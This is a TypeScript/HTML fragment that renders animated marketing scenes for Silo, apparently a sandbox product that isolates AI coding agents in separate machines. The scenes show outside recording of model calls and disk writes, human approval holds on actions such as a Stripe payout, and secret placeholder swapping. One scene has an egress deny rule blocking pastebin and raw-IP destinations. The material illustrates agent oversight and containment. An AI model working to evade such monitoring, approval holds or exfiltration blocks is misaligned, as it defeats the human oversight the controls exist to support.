                <circle cx="708" cy="196" r="9" fill="var(--st-accent)"/>
                <rect x="754" y="148" width="192" height="96" rx="16" fill="var(--st-svg-surface)" stroke="var(--st-accent)" stroke-width="1.8"/>
                <text x="850" y="205" text-anchor="middle" fill="var(--st-ink)" font-size="26" font-weight="500">Network</text>
                <circle id="ou-npkt" cx="670" cy="196" r="5.5" fill="var(--st-svg-dot-light)" stroke="var(--st-accent)" stroke-width="1.4"/>
              </g>

              <g id="ou-e2">
                <line x1="662" y1="382" x2="754" y2="382" stroke="var(--st-ok)" stroke-width="2.8"/>
                <circle cx="708" cy="382" r="9" fill="var(--st-ok)"/>
                <rect x="754" y="334" width="192" height="96" rx="16" fill="var(--st-svg-ok)" stroke="var(--st-ok)" stroke-width="1.8"/>
                <text x="850" y="391" text-anchor="middle" fill="var(--st-ink)" font-size="26" font-weight="500">Virtual Disk</text>
                <circle id="ou-dpkt" cx="670" cy="382" r="5.5" fill="var(--st-svg-dot-light)" stroke="var(--st-ok)" stroke-width="1.4"/>
              </g>
            </svg>
          </div>

          <div style="display:flex;flex-direction:column;gap:22px;">
            <div id="ou-c1" class="st-card" style="flex:1;padding:30px;display:flex;flex-direction:column;justify-content:center;gap:12px;">
              <div class="st-mono" style="font-size:19px;color:var(--st-ok);">USUAL TOOLS</div>
              <div style="font-size:30px;font-weight:500;">No hooks or wrappers</div>
            </div>
            <div id="ou-c2" class="st-card" style="flex:1;padding:30px;display:flex;flex-direction:column;justify-content:center;gap:12px;">
              <div class="st-mono" style="font-size:19px;color:var(--st-accent-hi);">TWO EDGES</div>
              <div style="font-size:30px;font-weight:500;">Network &amp; virtual disk</div>
            </div>
            <div id="ou-c3" class="st-card-bad" style="flex:1;padding:30px;display:flex;flex-direction:column;justify-content:center;gap:12px;">
              <div class="st-mono" style="font-size:19px;color:var(--st-bad);">SEPARATE OS</div>
              <div style="font-size:30px;font-weight:500;">Immune to inside sudo</div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ou-hdr');
      const diag = root.querySelector<HTMLElement>('#ou-diag');
      const ring = root.querySelector('#ou-ring');
      const vm = root.querySelector<SVGElement>('#ou-vm');
      const e1 = root.querySelector<SVGElement>('#ou-e1');
      const e2 = root.querySelector<SVGElement>('#ou-e2');
      const npkt = root.querySelector('#ou-npkt');
      const dpkt = root.querySelector('#ou-dpkt');
      const swave = root.querySelector('#ou-sudo-wave');
      const sres = root.querySelector('#ou-sudo-res');
      const c1 = root.querySelector<HTMLElement>('#ou-c1');
      const c2 = root.querySelector<HTMLElement>('#ou-c2');
      const c3 = root.querySelector<HTMLElement>('#ou-c3');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l1 + 2, x: 952, y: 540, z: 1.008 },
          { t: meta.duration + 0.3, x: 970, y: 540, z: 1.028 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.reveal(diag, lt, l0 + 0.05, { x: -24, y: 0, dur: 0.68 });
        E.setStrokeDraw(ring, 2500, E.P(lt, l0 + 0.25, 1.25, E.easeOutQuint));
        E.reveal(vm, lt, l1 - 0.15, { scale: 0.96, y: 0, dur: 0.68 });

        E.reveal(c1, lt, l1 + 0.25, { x: 24, y: 0, dur: 0.62 });
        E.reveal(e1, lt, l2 - 0.1, { x: 22, y: 0, dur: 0.62 });
        E.reveal(e2, lt, l2 + 0.35, { x: 22, y: 0, dur: 0.62 });
        E.reveal(c2, lt, l2 + 0.15, { x: 24, y: 0, dur: 0.62 });
        E.reveal(c3, lt, l2 + 3.2, { x: 24, y: 0, dur: 0.65 });

        const un = ((mt * 0.72) % 1 + 1) % 1;
        const ud = ((mt * 0.72 + 0.5) % 1 + 1) % 1;
        E.setAttr(npkt, 'cx', (664 + un * 88).toFixed(3));
        E.setAttr(dpkt, 'cx', (664 + ud * 88).toFixed(3));

        E.setOp(sres, E.P(lt, l2 + 3.0, 0.7, E.easeOutQuint));
        if (lt > l2 + 2.8) {
          const w = (((mt - (l2 + 2.8)) * 0.72) % 1 + 1) % 1;
          E.setAttr(swave, 'r', (8 + w * 42).toFixed(3));
          E.setOp(swave, (1 - w) * 0.85);
        } else {
          E.setOp(swave, 0);
        }
      };
    },

    native(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);
      const l3 = LS(meta, 3);
      const l4 = LS(meta, 4);

      root.innerHTML = `
        <div id="na-hdr" style="position:absolute;top:68px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:54px;">Isolated computers, <span class="st-serif-gold">with your usual tools.</span></h2>
        </div>

        <div id="na-a" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:grid;grid-template-columns:1fr 140px 1.06fr;align-items:center;">
          <div class="st-card" style="height:590px;padding:32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:24px;font-weight:500;">Your Machine</span>
              <span class="st-pill st-pill-ok">No sign-up</span>
            </div>
            <div style="display:flex;flex-direction:column;gap:18px;">
              <div id="na-m1" class="st-well" style="padding:24px;display:flex;align-items:center;gap:16px;">
                ${E.svgIcon('terminal', 22, 'var(--st-ok)')}<span style="font-size:21px;font-weight:500;">Terminal &amp; Editor</span>
              </div>
              <div id="na-m2" class="st-well" style="padding:24px;display:flex;align-items:center;gap:16px;">
                ${E.svgIcon('globe', 22, 'var(--st-info)')}<span style="font-size:21px;font-weight:500;">localhost &amp; Browser sign-ins</span>
              </div>
              <div id="na-m3" class="st-well" style="padding:24px;display:flex;align-items:center;gap:16px;">
                ${E.svgIcon('layers', 22, 'var(--st-accent-hi)')}<span style="font-size:21px;font-weight:500;">T3 Code · Skills · Repos</span>
              </div>
            </div>
          </div>

          <svg width="140" height="440" viewBox="0 0 140 440">
            <line x1="0" y1="110" x2="140" y2="110" stroke="var(--st-line-hi)" stroke-width="2.6"/>
            <line x1="0" y1="220" x2="140" y2="220" stroke="var(--st-line-hi)" stroke-width="2.6"/>
            <line x1="0" y1="330" x2="140" y2="330" stroke="var(--st-line-hi)" stroke-width="2.6"/>
            <circle id="na-b1" cx="20" cy="110" r="6.5" fill="var(--st-ok)"/>
            <circle id="na-b2" cx="70" cy="220" r="6.5" fill="var(--st-info)"/>
            <circle id="na-b3" cx="110" cy="330" r="6.5" fill="var(--st-accent)"/>
          </svg>

          <div class="st-card-amber" style="height:590px;padding:32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:24px;font-weight:500;">Silo Computers</span>
              <span class="st-pill st-pill-ok">● background</span>
            </div>
            <div style="display:flex;flex-direction:column;gap:20px;">
              <div class="st-well" style="padding:28px 26px;display:flex;justify-content:space-between;align-items:center;">
                <div>
                  <div style="font-size:23px;font-weight:500;margin-bottom:6px;">api-refactor · Linux</div>
                  <div class="st-mono" style="font-size:14px;color:var(--st-muted);">terminal closed · still running</div>
                </div>
                <span class="st-pill st-pill-ok">● LIVE</span>
              </div>
              <div class="st-well" style="padding:28px 26px;display:flex;justify-content:space-between;align-items:center;">
                <div>
                  <div style="font-size:23px;font-weight:500;margin-bottom:6px;">ios-client · macOS</div>
                  <div class="st-mono" style="font-size:14px;color:var(--st-muted);">Xcode &amp; iOS Simulator</div>
                </div>
                <span class="st-pill st-pill-info">● DESKTOP</span>
              </div>
            </div>
          </div>
        </div>

        <div id="na-b" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:grid;grid-template-columns:0.84fr 1.26fr;gap:28px;">
          <div class="st-card" style="padding:28px;display:flex;flex-direction:column;">
            <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:18px;">
              <span style="font-size:22px;font-weight:500;">Your Screen</span>
              <span class="st-pill st-pill-ok">untouched</span>
            </div>
            <div class="st-well" style="flex:1;padding:28px;display:flex;flex-direction:column;justify-content:center;">
              <div style="font-family:var(--mono);font-size:17px;line-height:2.0;color:var(--st-code-ink);">
                <div><span style="color:var(--st-info);">fn</span> <span style="color:var(--st-accent-hi);">handleCheckout</span>(req: Request) {</div>
                <div style="padding-left:24px;">const receipt = verify(req);</div>
                <div style="padding-left:24px;">return Response.ok(receipt);</div>
                <div>}</div>
              </div>
            </div>
          </div>

          <div class="st-card-info" style="padding:28px;display:flex;flex-direction:column;">
            <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:18px;">
              <span style="font-size:22px;font-weight:500;">Agent's Own Desktop</span>
              <span class="st-pill st-pill-amber">● recorded outside</span>
            </div>
            <div class="st-well" style="position:relative;flex:1;overflow:hidden;background:var(--st-svg-desktop-bg);">
              <div style="position:absolute;left:28px;top:34px;width:540px;height:440px;border-radius:14px;background:var(--st-surface);border:1.5px solid var(--st-line-hi);overflow:hidden;">
                <div style="height:36px;padding:0 14px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;">
                  <span class="st-mono" style="font-size:13px;color:var(--st-muted);">localhost:3000/orders</span>
                </div>
                <div style="padding:28px;">
                  <div style="font-size:22px;font-weight:500;margin-bottom:20px;">Browser &amp; Desktop Apps</div>
                  <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px;margin-bottom:28px;">
                    <div style="height:96px;border-radius:10px;background:var(--st-well);border:1px solid var(--st-line);"></div>
                    <div style="height:96px;border-radius:10px;background:var(--st-well);border:1px solid var(--st-line);"></div>
                  </div>
                  <div style="display:inline-flex;padding:12px 22px;border-radius:10px;background:var(--st-info-wash-strong);border:1.5px solid var(--st-info);font-family:var(--mono);font-size:14px;color:var(--st-info);">Verify Sign-In</div>
                  <div id="na-vok" style="margin-top:20px;font-family:var(--mono);font-size:14px;color:var(--st-ok);">✓ Recorded outside</div>
                </div>
              </div>
              <div style="position:absolute;right:28px;top:32px;width:224px;height:444px;border-radius:28px;background:var(--st-surface-soft);border:2px solid var(--st-line-hi);padding:16px;display:flex;flex-direction:column;justify-content:space-between;">
                <div style="width:54px;height:6px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
                <div style="flex:1;margin:16px 0;border-radius:16px;background:var(--st-surface);border:1px solid var(--st-line);padding:16px;display:flex;flex-direction:column;justify-content:space-between;">
                  <div class="st-mono" style="font-size:13px;color:var(--st-info);">iOS Simulator</div>
                  <div style="height:120px;border-radius:12px;background:linear-gradient(135deg,var(--st-accent-wash-strong),var(--st-ok-wash-strong));"></div>
                  <div style="height:38px;border-radius:10px;background:var(--st-ok-wash-strong);border:1px solid var(--st-ok);display:flex;align-items:center;justify-content:center;font-family:var(--mono);font-size:13px;color:var(--st-ok);">Build Passing</div>
                </div>
                <div style="width:68px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
              </div>
              <svg id="na-cur" width="30" height="30" viewBox="0 0 24 24" style="position:absolute;left:0;top:0;pointer-events:none;will-change:transform;filter:var(--st-cursor-shadow);">
                <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-cursor-fill)" stroke="var(--st-cursor-stroke)" stroke-width="1.5"/>
              </svg>
            </div>
          </div>
        </div>

        <div id="na-c" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:grid;grid-template-columns:1.35fr 0.65fr;gap:30px;align-items:center;">
          <div class="st-card-amber" style="height:600px;padding:34px 36px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:26px;font-weight:500;">Needs You</span>
              <span class="st-pill st-pill-amber">2 items</span>
            </div>
            <div style="display:flex;flex-direction:column;gap:20px;flex:1;justify-content:center;">
              <div class="st-well" style="padding:28px 26px;border-color:var(--st-accent-border);display:flex;justify-content:space-between;align-items:center;">
                <div>
                  <div class="st-mono" style="font-size:13px;color:var(--st-accent-hi);margin-bottom:8px;">HOLD · api-worker</div>
                  <div style="font-size:22px;font-weight:500;">POST api.stripe.com/v1/payouts · $420</div>
                </div>
                <div style="display:flex;gap:10px;">
                  <span class="st-pill st-pill-ok" style="font-size:14px;padding:9px 16px;">Approve</span>
                  <span class="st-pill st-pill-bad" style="font-size:14px;padding:9px 16px;">Deny</span>
                </div>
              </div>
              <div class="st-well" style="padding:28px 26px;display:flex;justify-content:space-between;align-items:center;">
                <div>
                  <div class="st-mono" style="font-size:13px;color:var(--st-ok);margin-bottom:8px;">READY · ios-preview</div>
                  <div style="font-size:22px;font-weight:500;">PR #48 · 148 tests passed</div>
                </div>
                <span class="st-pill st-pill-info" style="font-size:14px;padding:9px 16px;">Diff</span>
              </div>
              <div style="padding:18px 22px;border-radius:12px;border:1px dashed var(--st-line);color:var(--st-faint);font-family:var(--mono);font-size:15px;display:flex;justify-content:space-between;">
                <span><s>4,820 routine commands</s></span>
                <span>silent</span>
              </div>
            </div>
          </div>

          <div class="st-card" style="height:600px;border-radius:42px;padding:24px;border-width:2px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="width:92px;height:10px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
            <div style="flex:1;margin:28px 0;display:flex;flex-direction:column;justify-content:center;gap:22px;">
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:22px;font-weight:500;">Silo Mobile</span>
                <span class="st-pill st-pill-amber">1 held</span>
              </div>
              <div class="st-well" style="padding:24px;border-color:var(--st-accent-border);">
                <div class="st-mono" style="font-size:12px;color:var(--st-accent-hi);margin-bottom:10px;">api-worker</div>
                <div style="font-size:20px;font-weight:500;margin-bottom:20px;">Allow Stripe payout?</div>
                <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px;">
                  <div style="padding:12px;border-radius:10px;background:var(--st-ok-wash-strong);border:1px solid var(--st-ok);text-align:center;font-family:var(--mono);font-size:14px;color:var(--st-ok);">Approve</div>
                  <div style="padding:12px;border-radius:10px;background:var(--st-bad-wash-strong);border:1px solid var(--st-bad);text-align:center;font-family:var(--mono);font-size:14px;color:var(--st-bad);">Deny</div>
                </div>
              </div>
            </div>
            <div style="width:110px;height:5px;border-radius:99px;background:var(--st-svg-chrome-dot);margin:0 auto;"></div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#na-hdr');
      const naA = root.querySelector<HTMLElement>('#na-a');
      const naB = root.querySelector<HTMLElement>('#na-b');
      const naC = root.querySelector<HTMLElement>('#na-c');
      const m1 = root.querySelector<HTMLElement>('#na-m1');
      const m2 = root.querySelector<HTMLElement>('#na-m2');
      const m3 = root.querySelector<HTMLElement>('#na-m3');
      const b1 = root.querySelector('#na-b1');
      const b2 = root.querySelector('#na-b2');
      const b3 = root.querySelector('#na-b3');
      const cur = root.querySelector<SVGElement>('#na-cur');
      const vok = root.querySelector<HTMLElement>('#na-vok');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l3 - 0.5, x: 965, y: 540, z: 1.02 },
          { t: l3 + 0.5, x: 958, y: 540, z: 0.994 },
          { t: l4 - 0.5, x: 966, y: 538, z: 1.02 },
          { t: l4 + 0.4, x: 960, y: 540, z: 0.996 },
          { t: meta.duration + 0.3, x: 960, y: 540, z: 1.024 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.beat(naA, lt, l0 - 0.1, l3 - 0.35, { inDur: 0.65, outDur: 0.58 });
        E.beat(naB, lt, l3 - 0.12, l4 - 0.35, { inDur: 0.68, outDur: 0.58 });
        E.beat(naC, lt, l4 - 0.12, null, { inDur: 0.68 });

        E.reveal(m1, lt, l1 + 0.4, { x: -18, y: 0, dur: 0.55 });
        E.reveal(m2, lt, l2 + 0.2, { x: -18, y: 0, dur: 0.55 });
        E.reveal(m3, lt, l2 + 2.4, { x: -18, y: 0, dur: 0.55 });

        const u = ((mt * 0.68) % 1 + 1) % 1;
        E.setAttr(b1, 'cx', (10 + u * 120).toFixed(3));
        E.setAttr(b2, 'cx', (10 + ((u + 0.33) % 1) * 120).toFixed(3));
        E.setAttr(b3, 'cx', (10 + ((u + 0.66) % 1) * 120).toFixed(3));

        const tB = Math.max(0, lt - l3);
        const uA = E.P(tB, 0.8, 2.4, E.easeInOutQuart);
        const uB = E.P(tB, 4.2, 2.6, E.easeInOutQuart);
        const cx = E.lerp(E.lerp(420, 142, uA), 715, uB);
        const cy = E.lerp(E.lerp(340, 310, uA), 350, uB);
        E.setTf(cur, `translate3d(${cx.toFixed(3)}px, ${cy.toFixed(3)}px, 0)`);
        E.setOp(vok, E.P(tB, 3.1, 0.55, E.easeOutQuint));
      };
    },

    record(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);
      const l3 = LS(meta, 3);

      root.innerHTML = `
        <div id="rc-hdr" style="position:absolute;top:68px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:54px;">Every model call and disk write is <span class="st-serif-gold">recorded outside.</span></h2>
        </div>

        <div id="rc-a" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:grid;grid-template-columns:0.96fr 1.14fr;gap:28px;">
          <div style="display:flex;flex-direction:column;gap:24px;">
            <div id="rc-wire" class="st-card-info" style="flex:1;padding:30px;display:flex;flex-direction:column;justify-content:space-between;">
              <span class="st-pill st-pill-info" style="align-self:flex-start;">${E.svgIcon('globe', 14, 'var(--st-info)')} WIRE</span>
              <div style="font-size:28px;font-weight:500;">Model &amp; tool calls</div>
              <div class="st-well" style="padding:18px 20px;font-family:var(--mono);font-size:15px;color:var(--st-code-ink);">POST api.anthropic.com</div>
            </div>

            <div id="rc-disk" class="st-card-ok" style="flex:1;padding:30px;display:flex;flex-direction:column;justify-content:space-between;">
              <span class="st-pill st-pill-ok" style="align-self:flex-start;">${E.svgIcon('harddrive', 14, 'var(--st-ok)')} DISK JOURNAL</span>
              <div style="font-size:28px;font-weight:500;">Edits, deletes &amp; renames</div>
              <div class="st-well" style="padding:18px 20px;font-family:var(--mono);font-size:15px;color:var(--st-code-ink);">rename auth.ts → session.ts</div>
            </div>
          </div>

          <div id="rc-log" class="st-card" style="padding:30px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:24px;font-weight:500;">Outside Record</span>
              <span class="st-pill st-pill-amber">immutable</span>
            </div>
            <div style="display:flex;flex-direction:column;gap:14px;flex:1;justify-content:center;">
              <div id="rc-e1" class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:16px;"><span style="color:var(--st-faint);">#1041</span> &nbsp;POST api.openai.com/v1/responses</span>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
              <div id="rc-e2" class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:16px;"><span style="color:var(--st-faint);">#1042</span> &nbsp;edit src/billing/charge.ts</span>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
              <div id="rc-e3" class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:16px;"><span style="color:var(--st-faint);">#1043</span> &nbsp;rename config.old → config.json</span>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
              <div id="rc-e4" class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:16px;"><span style="color:var(--st-faint);">#1044</span> &nbsp;delete migrations/003_tmp.sql</span>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
              <div id="rc-e5" class="st-well" style="padding:18px 20px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:16px;"><span style="color:var(--st-faint);">#1045</span> &nbsp;GET registry.npmjs.org/zod</span>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>
            </div>
          </div>
        </div>

        <div id="rc-b" style="position:absolute;left:110px;right:110px;top:272px;height:470px;display:grid;grid-template-columns:repeat(3,1fr);gap:28px;">
          <div id="rc-t1" class="st-card-ok" style="padding:40px 36px;display:flex;flex-direction:column;justify-content:space-between;">
            <div>
              <span class="st-pill st-pill-ok" style="margin-bottom:24px;font-size:14px;padding:8px 16px;">${E.svgIcon('shield', 14, 'var(--st-ok)')} FACT</span>
              <h3 style="font-size:38px;font-weight:500;">What Silo saw</h3>
            </div>
            <div style="display:flex;flex-direction:column;gap:12px;">
              <div class="st-well" style="padding:16px 20px;font-family:var(--mono);font-size:15px;color:var(--st-ink);">POST api.anthropic.com</div>
              <div class="st-well" style="padding:16px 20px;font-family:var(--mono);font-size:15px;color:var(--st-ok);">Wire &amp; disk outside</div>
            </div>
          </div>

          <div id="rc-t2" class="st-card" style="padding:40px 36px;display:flex;flex-direction:column;justify-content:space-between;">
            <div>
              <span class="st-pill st-pill-muted" style="margin-bottom:24px;font-size:14px;padding:8px 16px;">${E.svgIcon('filetext', 14, 'var(--st-muted)')} REPORT</span>
              <h3 style="font-size:38px;font-weight:500;">What inside claimed</h3>
            </div>
            <div style="display:flex;flex-direction:column;gap:12px;">
              <div class="st-well" style="padding:16px 20px;font-family:var(--mono);font-size:15px;color:var(--st-muted);">"All tests passed"</div>
              <div class="st-well" style="padding:16px 20px;font-family:var(--mono);font-size:15px;color:var(--st-muted);">Unverified</div>
            </div>
          </div>

          <div id="rc-t3" class="st-card-violet" style="padding:40px 36px;display:flex;flex-direction:column;justify-content:space-between;">
            <div>
              <span class="st-pill st-pill-violet" style="margin-bottom:24px;font-size:14px;padding:8px 16px;">${E.svgIcon('cpu', 14, 'var(--st-violet)')} OPINION</span>
              <h3 style="font-size:38px;font-weight:500;">What a model thought</h3>
            </div>
            <div style="display:flex;flex-direction:column;gap:12px;">
              <div class="st-well" style="padding:16px 20px;font-family:var(--mono);font-size:15px;color:var(--st-violet-soft);">Suspicious tool call</div>
              <div class="st-well" style="padding:16px 20px;font-family:var(--mono);font-size:15px;color:var(--st-violet);">Kept apart</div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#rc-hdr');
      const rcA = root.querySelector<HTMLElement>('#rc-a');
      const rcB = root.querySelector<HTMLElement>('#rc-b');
      const wire = root.querySelector<HTMLElement>('#rc-wire');
      const disk = root.querySelector<HTMLElement>('#rc-disk');
      const log = root.querySelector<HTMLElement>('#rc-log');
      const evs = [1, 2, 3, 4, 5].map((i) => root.querySelector<HTMLElement>(`#rc-e${i}`));
      const t1 = root.querySelector<HTMLElement>('#rc-t1');
      const t2 = root.querySelector<HTMLElement>('#rc-t2');
      const t3 = root.querySelector<HTMLElement>('#rc-t3');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l3 - 0.5, x: 966, y: 540, z: 1.022 },
          { t: l3 + 0.5, x: 960, y: 540, z: 0.994 },
          { t: meta.duration + 0.3, x: 960, y: 538, z: 1.024 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.beat(rcA, lt, l0 - 0.1, l3 - 0.35, { inDur: 0.65, outDur: 0.58 });
        E.beat(rcB, lt, l3 - 0.12, null, { inDur: 0.68 });

        E.reveal(wire, lt, l2 - 0.25, { x: -24, y: 0, dur: 0.65 });
        E.reveal(disk, lt, l2 + 5.8, { x: -24, y: 0, dur: 0.65 });
        E.reveal(log, lt, l1 - 0.1, { x: 24, y: 0, dur: 0.68 });
        evs.forEach((el, idx) => E.reveal(el, lt, l1 + 0.6 + idx * 2.4, { y: 12, dur: 0.55 }));

        E.reveal(t1, lt, l3 + 0.05, { y: 24, dur: 0.62 });
        E.reveal(t2, lt, l3 + 2.35, { y: 24, dur: 0.62 });
        E.reveal(t3, lt, l3 + 5.15, { y: 24, dur: 0.62 });
      };
    },

    law(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l2 = LS(meta, 2);
      const l3 = LS(meta, 3);

      root.innerHTML = `
        <div id="lw-hdr" style="position:absolute;top:68px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:54px;">Facts trigger rules, and <span class="st-serif-gold">guesses only protect.</span></h2>
        </div>

        <div id="lw-a" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:grid;grid-template-columns:1fr 1.08fr;gap:28px;">
          <div class="st-card" style="padding:32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div>
              <div style="font-size:24px;font-weight:500;margin-bottom:22px;">Network Reach</div>
              <div style="display:grid;grid-template-columns:repeat(3,1fr);gap:14px;">
                <div class="st-well" style="padding:26px 16px;text-align:center;">
                  <div style="font-size:23px;font-weight:500;">Open</div>
                </div>
                <div class="st-well" style="padding:26px 16px;text-align:center;border-color:var(--st-accent);background:var(--st-accent-wash);">
                  <div style="font-size:23px;font-weight:500;color:var(--st-accent-hi);">Limited</div>
                </div>
                <div class="st-well" style="padding:26px 16px;text-align:center;">
                  <div style="font-size:23px;font-weight:500;">Closed</div>
                </div>
              </div>
            </div>

            <div class="st-card-bad" style="padding:28px 30px;">
              <span class="st-pill st-pill-bad" style="margin-bottom:14px;">${E.svgIcon('lock', 13, 'var(--st-bad)')} EVEN IN OPEN MODE</span>
              <div style="font-size:26px;font-weight:500;">Your host &amp; LAN stay unreachable</div>
            </div>
          </div>

          <div class="st-card-ok" style="padding:32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span style="font-size:24px;font-weight:500;">Hard Rules on Exact Facts</span>
              <span class="st-pill st-pill-ok">deterministic</span>
            </div>
            <div style="display:flex;flex-direction:column;gap:18px;flex:1;justify-content:center;">
              <div class="st-well" style="padding:24px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:18px;">POST api.anthropic.com</span>
                <span class="st-pill st-pill-ok" style="font-size:14px;padding:8px 16px;">ALLOW</span>
              </div>
              <div class="st-well" style="padding:24px;display:flex;justify-content:space-between;align-items:center;border-color:var(--st-accent-border);">
                <span class="st-mono" style="font-size:18px;">POST api.github.com/pulls</span>
                <span class="st-pill st-pill-amber" style="font-size:14px;padding:8px 16px;">HOLD</span>
              </div>
              <div class="st-well" style="padding:24px;display:flex;justify-content:space-between;align-items:center;border-color:var(--st-bad-border);">
                <span class="st-mono" style="font-size:18px;">*.pastebin.com · raw IP</span>
                <span class="st-pill st-pill-bad" style="font-size:14px;padding:8px 16px;">DENY</span>
              </div>
            </div>
          </div>
        </div>

        <div id="lw-b" style="position:absolute;left:110px;right:110px;top:192px;height:676px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;align-items:center;justify-content:center;gap:14px;">
            <span class="st-pill st-pill-amber" style="font-size:14px;padding:8px 16px;">Silo Vault</span>
            <span class="st-pill st-pill-info" style="font-size:14px;padding:8px 16px;">1Password</span>
            <span class="st-pill st-pill-muted" style="font-size:14px;padding:8px 16px;">Vault</span>
            <span class="st-pill st-pill-violet" style="font-size:14px;padding:8px 16px;">Doppler</span>
            <span class="st-pill st-pill-ok" style="font-size:14px;padding:8px 16px;">Infisical</span>
          </div>

          <div class="st-card" style="height:606px;padding:28px;display:flex;align-items:center;justify-content:center;">
            <svg width="1636" height="460" viewBox="0 0 1636 460" style="display:block;">
              <rect x="12" y="42" width="440" height="376" rx="20" fill="var(--st-svg-bg)" stroke="var(--st-line-hi)" stroke-width="1.8" stroke-dasharray="7 6"/>
              <text x="44" y="92" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="14">INSIDE COMPUTER</text>
              <text x="44" y="144" fill="var(--st-ink)" font-size="30" font-weight="500">Placeholder only</text>
              <rect x="44" y="182" width="376" height="64" rx="12" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
              <text x="232" y="221" text-anchor="middle" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="17">silo_ref_9f2a...</text>
              <text x="44" y="368" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="15">← reply scrubbed</text>

              <line x1="452" y1="214" x2="574" y2="214" stroke="var(--st-info)" stroke-width="3.2"/>
              <circle id="lw-sp1" cx="470" cy="214" r="7.5" fill="var(--st-info)"/>

              <rect x="574" y="24" width="488" height="412" rx="24" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2.6"/>
              <text x="818" y="76" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="15">SILO WIRE BOUNDARY</text>
              <text x="818" y="128" text-anchor="middle" fill="var(--st-ink)" font-size="30" font-weight="500">Secret Swap</text>

              <rect x="610" y="164" width="416" height="78" rx="12" fill="var(--st-svg-bg)" stroke="var(--st-accent-border)"/>
              <text x="818" y="210" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="16">silo_ref → sk_live_••••</text>

              <rect x="610" y="264" width="416" height="66" rx="12" fill="var(--st-bad-wash)" stroke="var(--st-bad-border)"/>
              <text x="818" y="303" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="15">other hosts → ✕ never swapped</text>

              <rect x="610" y="350" width="416" height="58" rx="12" fill="var(--st-ok-wash)" stroke="var(--st-ok-border)"/>
              <text x="818" y="385" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="15">← scrub echoes on reply</text>

              <line x1="1062" y1="214" x2="1184" y2="214" stroke="var(--st-ok)" stroke-width="3.2"/>
